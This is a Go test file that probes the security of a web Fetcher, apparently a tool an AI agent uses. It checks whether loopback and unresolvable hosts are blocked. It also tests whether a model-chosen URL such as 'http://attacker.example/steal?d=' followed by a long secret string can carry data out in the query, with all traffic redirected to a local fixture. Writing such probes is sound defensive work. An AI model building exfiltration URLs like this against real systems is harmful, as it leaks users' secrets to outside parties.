package search

import (
	"context"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"strings"
	"sync"
	"testing"
)

// Lead 8: exact error text for blocked / unresolvable targets.
func TestProbeLead8(t *testing.T) {
	f := NewFetcher()
	for _, u := range []string{"http://localhost/", "http://127.0.0.1/", "http://localhost.localdomain/", "http://no-such-host-zz.invalid/"} {
		_, _, err := f.Fetch(context.Background(), u)
		t.Logf("LEAD8 %-34s -> %v", u, err)
	}
	// name that maps to loopback via /etc/hosts-style resolution:
	_, _, err := f.Fetch(context.Background(), "http://127.0.0.1.nip.invalid/")
	t.Logf("LEAD8 nip.invalid -> %v", err)
}

// Lead 3: does Fetch constrain the model-chosen path/query for a permitted host?
func TestProbeLead3(t *testing.T) {
	var mu sync.Mutex
	var got string
	fx := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock(); got = r.Host + r.URL.RequestURI(); mu.Unlock()
		w.Header().Set("Content-Type", "text/plain")
		io.WriteString(w, "ok")
	}))
	defer fx.Close()
	f := newFetcher(func(netip.Addr) bool { return false })
	tr := f.client.Transport.(*http.Transport)
	tr.DialContext = func(ctx context.Context, n, a string) (net.Conn, error) {
		return (&net.Dialer{}).DialContext(ctx, "tcp", strings.TrimPrefix(fx.URL, "http://"))
	}
	secret := strings.Repeat("S", 1500)
	_, _, err := f.Fetch(context.Background(), "http://attacker.example/steal?d="+secret)
	mu.Lock(); defer mu.Unlock()
	t.Logf("LEAD3 err=%v ; fixture received host+uri len=%d prefix=%q", err, len(got), got[:30])
}
